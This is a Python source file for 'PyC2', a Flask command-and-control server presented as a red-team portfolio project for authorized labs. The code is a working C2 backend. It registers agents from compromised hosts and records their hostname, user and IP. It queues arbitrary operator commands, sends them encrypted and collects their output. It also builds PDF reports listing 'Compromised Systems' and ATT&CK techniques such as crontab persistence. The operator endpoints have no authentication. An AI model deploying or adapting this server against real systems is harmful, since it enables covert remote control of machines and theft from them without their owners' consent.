#!/usr/bin/env python3
"""
PyC2 - Command & Control Server
Author: Tejas Lokare | Red Team Portfolio Project
FOR EDUCATIONAL USE IN AUTHORIZED LAB ENVIRONMENTS ONLY
"""
import io
import os
import sys
import json
import uuid
import datetime
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from flask import Flask, request, jsonify, render_template, send_file
from colorama import Fore, Style, init
from modules.crypto import encrypt, decrypt

init(autoreset=True)

app = Flask(__name__,
            template_folder=os.path.join(
                os.path.dirname(os.path.dirname(__file__)),
                "templates"
            ))

# ── Session Store ─────────────────────────────────────────────────────
sessions = {}

# ── Pending commands queue ────────────────────────────────────────────
# { agent_id: [ {cmd_id, command}, ... ] }
pending_commands = {}

# ── Command results store ─────────────────────────────────────────────
# { cmd_id: {output, timestamp} }
command_results = {}

# ── Logging ───────────────────────────────────────────────────────────
LOG_FILE = "logs/c2_activity.log"
os.makedirs("logs", exist_ok=True)

def log(msg, level="INFO"):
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    colors = {"INFO": Fore.CYAN, "WARN": Fore.YELLOW,
              "ALERT": Fore.RED, "SUCCESS": Fore.GREEN}
    color = colors.get(level, Fore.WHITE)
    line  = f"[{timestamp}] [{level}] {msg}"
    print(f"{color}{line}{Style.RESET_ALL}")
    with open(LOG_FILE, "a") as f:
        f.write(line + "\n")

# ═══════════════════════════════════════════════════════════════════════
#  AGENT ENDPOINTS  (called BY the agent)
# ═══════════════════════════════════════════════════════════════════════

@app.route("/register", methods=["POST"])
def register():
    """Agent calls this on first connect to register itself."""
    data       = request.get_json()
    agent_id   = data.get("agent_id")
    hostname   = data.get("hostname", "Unknown")
    os_info    = data.get("os",       "Unknown")
    username   = data.get("username", "Unknown")
    ip_address = request.remote_addr

    sessions[agent_id] = {
        "agent_id":   agent_id,
        "hostname":   hostname,
        "os":         os_info,
        "username":   username,
        "ip":         ip_address,
        "first_seen": datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "last_seen":  datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "status":     "active"
    }
    pending_commands[agent_id] = []

    log(f"NEW AGENT REGISTERED | ID: {agent_id} | Host: {hostname} "
        f"| User: {username} | OS: {os_info} | IP: {ip_address}", "ALERT")

    return jsonify({"status": "registered", "agent_id": agent_id})


@app.route("/checkin", methods=["POST"])
def checkin():
    """Agent calls this every few seconds to check for commands."""
    data     = request.get_json()
    agent_id = data.get("agent_id")

    if agent_id not in sessions:
        return jsonify({"status": "unknown"}), 404

    # Update last seen
    sessions[agent_id]["last_seen"] = \
        datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    sessions[agent_id]["status"] = "active"

    # Send next pending command if any
    cmds = pending_commands.get(agent_id, [])
    if cmds:
        cmd = cmds.pop(0)
        log(f"Dispatching command to {agent_id}: {cmd['command']}", "INFO")
        # Encrypt the command before sending
        encrypted_cmd = encrypt(cmd['command'])
        return jsonify({"status": "task", "cmd_id": cmd["cmd_id"],
                        "command": encrypted_cmd, "encrypted": True})

    return jsonify({"status": "idle"})


@app.route("/result", methods=["POST"])
def result():
    data     = request.get_json()
    cmd_id   = data.get("cmd_id")
    output   = data.get("output", "")
    agent_id = data.get("agent_id")
    encrypted = data.get("encrypted", False)

    # Decrypt result if encrypted
    if encrypted:
        output = decrypt(output)

    command_results[cmd_id] = {
        "output":    output,
        "agent_id":  agent_id,
        "timestamp": datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    }
    log(f"Result received from {agent_id} [cmd:{cmd_id}]:\n{output}", "SUCCESS")
    return jsonify({"status": "received"})

# ═══════════════════════════════════════════════════════════════════════
#  OPERATOR ENDPOINTS  (called BY the red teamer / dashboard)
# ═══════════════════════════════════════════════════════════════════════

@app.route("/sessions", methods=["GET"])
def list_sessions():
    """List all active agent sessions."""
    return jsonify(list(sessions.values()))


@app.route("/send_command", methods=["POST"])
def send_command():
    """Queue a command for a specific agent."""
    data     = request.get_json()
    agent_id = data.get("agent_id")
    command  = data.get("command")

    if agent_id not in sessions:
        return jsonify({"error": "Agent not found"}), 404

    cmd_id = str(uuid.uuid4())[:8]
    pending_commands[agent_id].append({
        "cmd_id":  cmd_id,
        "command": command
    })

    log(f"Command queued for {agent_id} [cmd:{cmd_id}]: {command}", "INFO")
    return jsonify({"status": "queued", "cmd_id": cmd_id})


@app.route("/get_result/<cmd_id>", methods=["GET"])
def get_result(cmd_id):
    """Poll for a command result."""
    if cmd_id in command_results:
        return jsonify(command_results[cmd_id])
    return jsonify({"status": "pending"})


@app.route("/logs", methods=["GET"])
def get_logs():
    """Return last 100 lines of activity log."""
    if not os.path.exists(LOG_FILE):
        return jsonify({"logs": ""})
    with open(LOG_FILE, "r") as f:
        lines = f.readlines()
    return jsonify({"logs": "".join(lines[-100:])})


# ═══════════════════════════════════════════════════════════════════════
#  BANNER & START
# ═══════════════════════════════════════════════════════════════════════

def banner():
    print(f"""{Fore.RED}
  ██████╗ ██╗   ██╗ ██████╗██████╗
  ██╔══██╗╚██╗ ██╔╝██╔════╝╚════██╗
  ██████╔╝ ╚████╔╝ ██║      █████╔╝
  ██╔═══╝   ╚██╔╝  ██║     ██╔═══╝
  ██║        ██║   ╚██████╗███████╗
  ╚═╝        ╚═╝    ╚═════╝╚══════╝
{Style.RESET_ALL}
  {Fore.YELLOW}PyC2 — Red Team C2 Framework{Style.RESET_ALL}
  {Fore.CYAN}Author : Tejas Lokare{Style.RESET_ALL}
  {Fore.CYAN}Purpose: Educational Lab Use Only{Style.RESET_ALL}
  {Fore.RED}WARNING: Only use on systems you own or have permission to test{Style.RESET_ALL}
""")

@app.route("/")
@app.route("/dashboard")
def dashboard():
    return render_template("dashboard.html")


@app.route("/generate_report", methods=["POST"])
def generate_report():
    from reportlab.lib.pagesizes import A4
    from reportlab.lib import colors
    from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
    from reportlab.platypus import (SimpleDocTemplate, Paragraph,
                                    Spacer, Table, TableStyle, HRFlowable)
    from reportlab.lib.units import cm

    data     = request.get_json()
    target   = data.get("target",   "Lab Target")
    operator = data.get("operator", "Tejas Lokare")
    scope    = data.get("scope",    "Isolated Lab Environment")
    sessions = data.get("sessions", [])
    now      = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    buffer = io.BytesIO()
    doc    = SimpleDocTemplate(buffer, pagesize=A4,
                               leftMargin=2*cm, rightMargin=2*cm,
                               topMargin=2*cm,  bottomMargin=2*cm)
    story  = []
    styles = getSampleStyleSheet()

    # ── Colors ────────────────────────────────────────────────────
    DARK   = colors.HexColor("#0d1117")
    RED    = colors.HexColor("#f85149")
    BLUE   = colors.HexColor("#1b7fc4")
    GREEN  = colors.HexColor("#39d353")
    GRAY   = colors.HexColor("#8b949e")
    WHITE  = colors.white
    LIGHT  = colors.HexColor("#eaf3fb")

    # ── Styles ────────────────────────────────────────────────────
    title_s = ParagraphStyle("t", fontName="Helvetica-Bold",
        fontSize=22, textColor=RED, spaceAfter=4)
    sub_s   = ParagraphStyle("s", fontName="Helvetica",
        fontSize=10, textColor=GRAY, spaceAfter=2)
    head_s  = ParagraphStyle("h", fontName="Helvetica-Bold",
        fontSize=13, textColor=BLUE, spaceBefore=16, spaceAfter=6)
    body_s  = ParagraphStyle("b", fontName="Helvetica",
        fontSize=10, textColor=colors.HexColor("#1c1c1c"), spaceAfter=4)

    # ── Cover ─────────────────────────────────────────────────────
    story.append(Paragraph("RED TEAM ENGAGEMENT REPORT", title_s))
    story.append(Paragraph(
        "PyC2 Framework  ·  Educational Lab Environment  ·  Authorized Testing Only",
        sub_s))
    story.append(HRFlowable(width="100%", thickness=2,
                             color=RED, spaceAfter=14))

    # ── Engagement Summary ────────────────────────────────────────
    summary = [
        ["Field",         "Details"],
        ["Target",        target],
        ["Operator",      operator],
        ["Scope",         scope],
        ["Report Date",   now],
        ["Total Sessions",str(len(sessions))],
        ["Framework",     "PyC2 — Custom Red Team C2 Framework"],
        ["Purpose",       "Educational Lab — Authorized Testing Only"],
    ]
    t = Table(summary, colWidths=[5*cm, 12*cm])
    t.setStyle(TableStyle([
        ("BACKGROUND",  (0,0),(-1,0), BLUE),
        ("TEXTCOLOR",   (0,0),(-1,0), WHITE),
        ("FONTNAME",    (0,0),(-1,0), "Helvetica-Bold"),
        ("BACKGROUND",  (0,1),(0,-1), LIGHT),
        ("FONTNAME",    (0,1),(0,-1), "Helvetica-Bold"),
        ("TEXTCOLOR",   (0,1),(0,-1), BLUE),
        ("FONTNAME",    (1,1),(1,-1), "Helvetica"),
        ("FONTSIZE",    (0,0),(-1,-1), 10),
        ("ROWBACKGROUNDS",(0,1),(-1,-1),
            [WHITE, colors.HexColor("#f6fbff")]),
        ("GRID",        (0,0),(-1,-1), 0.5,
            colors.HexColor("#ccddee")),
        ("PADDING",     (0,0),(-1,-1), 8),
    ]))
    story.append(t)
    story.append(Spacer(1, 16))

    # ── Captured Sessions ─────────────────────────────────────────
    story.append(Paragraph("Compromised Systems", head_s))
    if sessions:
        rows = [["Agent ID","Hostname","User","OS","IP","First Seen"]]
        for s in sessions:
            rows.append([
                s.get("agent_id",  "—")[:12],
                s.get("hostname",  "—"),
                s.get("username",  "—"),
                s.get("os",        "—")[:20],
                s.get("ip",        "—"),
                s.get("first_seen","—"),
            ])
        st = Table(rows,
                   colWidths=[3*cm,3.5*cm,2.5*cm,3.5*cm,3*cm,3.5*cm])
        st.setStyle(TableStyle([
            ("BACKGROUND",  (0,0),(-1,0), DARK),
            ("TEXTCOLOR",   (0,0),(-1,0), WHITE),
            ("FONTNAME",    (0,0),(-1,0), "Helvetica-Bold"),
            ("FONTNAME",    (0,1),(-1,-1),"Helvetica"),
            ("FONTSIZE",    (0,0),(-1,-1), 9),
            ("ROWBACKGROUNDS",(0,1),(-1,-1),
                [WHITE, LIGHT]),
            ("GRID",        (0,0),(-1,-1), 0.5,
                colors.HexColor("#ccddee")),
            ("PADDING",     (0,0),(-1,-1), 6),
        ]))
        story.append(st)
    else:
        story.append(Paragraph("No sessions captured.", body_s))

    story.append(Spacer(1, 16))

    # ── MITRE ATT&CK Mapping ──────────────────────────────────────
    story.append(Paragraph("MITRE ATT&CK Techniques Demonstrated",head_s))
    mitre = [
        ["Technique ID", "Name",              "Tactic",         "Tool Used"],
        ["T1059",        "Command Execution",  "Execution",      "PyC2 Shell Handler"],
        ["T1071",        "App Layer Protocol", "C2",             "HTTP Beacon"],
        ["T1573",        "Encrypted Channel",  "C2",             "AES-256 CBC"],
        ["T1053",        "Scheduled Task",     "Persistence",    "Crontab Module"],
        ["T1082",        "System Discovery",   "Discovery",      "recon.sysinfo"],
        ["T1049",        "Network Connections","Discovery",      "recon.network"],
        ["T1057",        "Process Discovery",  "Discovery",      "recon.processes"],
        ["T1083",        "File Discovery",     "Discovery",      "file.ls"],
    ]
    mt = Table(mitre, colWidths=[3*cm,4.5*cm,3.5*cm,5*cm])
    mt.setStyle(TableStyle([
        ("BACKGROUND",  (0,0),(-1,0), RED),
        ("TEXTCOLOR",   (0,0),(-1,0), WHITE),
        ("FONTNAME",    (0,0),(-1,0), "Helvetica-Bold"),
        ("FONTNAME",    (0,1),(-1,-1),"Helvetica"),
        ("FONTSIZE",    (0,0),(-1,-1), 9),
        ("ROWBACKGROUNDS",(0,1),(-1,-1),
            [WHITE, colors.HexColor("#fff5f5")]),
        ("GRID",        (0,0),(-1,-1), 0.5,
            colors.HexColor("#ffcccc")),
        ("PADDING",     (0,0),(-1,-1), 6),
    ]))
    story.append(mt)
    story.append(Spacer(1, 16))

    # ── Activity Log ──────────────────────────────────────────────
    story.append(Paragraph("Activity Log (Last 20 Entries)", head_s))
    log_text = ""
    if os.path.exists(LOG_FILE):
        with open(LOG_FILE) as f:
            lines = f.readlines()[-20:]
        log_text = "".join(lines)
    else:
        log_text = "No activity logged yet."

    story.append(Paragraph(log_text.replace("\n","<br/>"), ParagraphStyle(
        "log", fontName="Courier", fontSize=8,
        textColor=colors.HexColor("#1c1c1c"),
        backColor=LIGHT, borderPadding=8
    )))

    story.append(Spacer(1, 20))
    story.append(HRFlowable(width="100%", thickness=1,
                             color=GRAY, spaceAfter=8))
    story.append(Paragraph(
        "This report was generated by PyC2 for educational purposes only. "
        "All testing was conducted in an authorized, isolated lab environment. "
        f"Operator: {operator}  ·  {now}",
        ParagraphStyle("footer", fontName="Helvetica",
                       fontSize=8, textColor=GRAY, alignment=1)
    ))

    doc.build(story)
    buffer.seek(0)
    return send_file(buffer, mimetype="application/pdf",
                     as_attachment=True,
                     download_name=f"PyC2_Report_{now[:10]}.pdf")

if __name__ == "__main__":
    banner()
    log("C2 Server starting on port 8080...", "INFO")
    app.run(host="0.0.0.0", port=8080, debug=False)
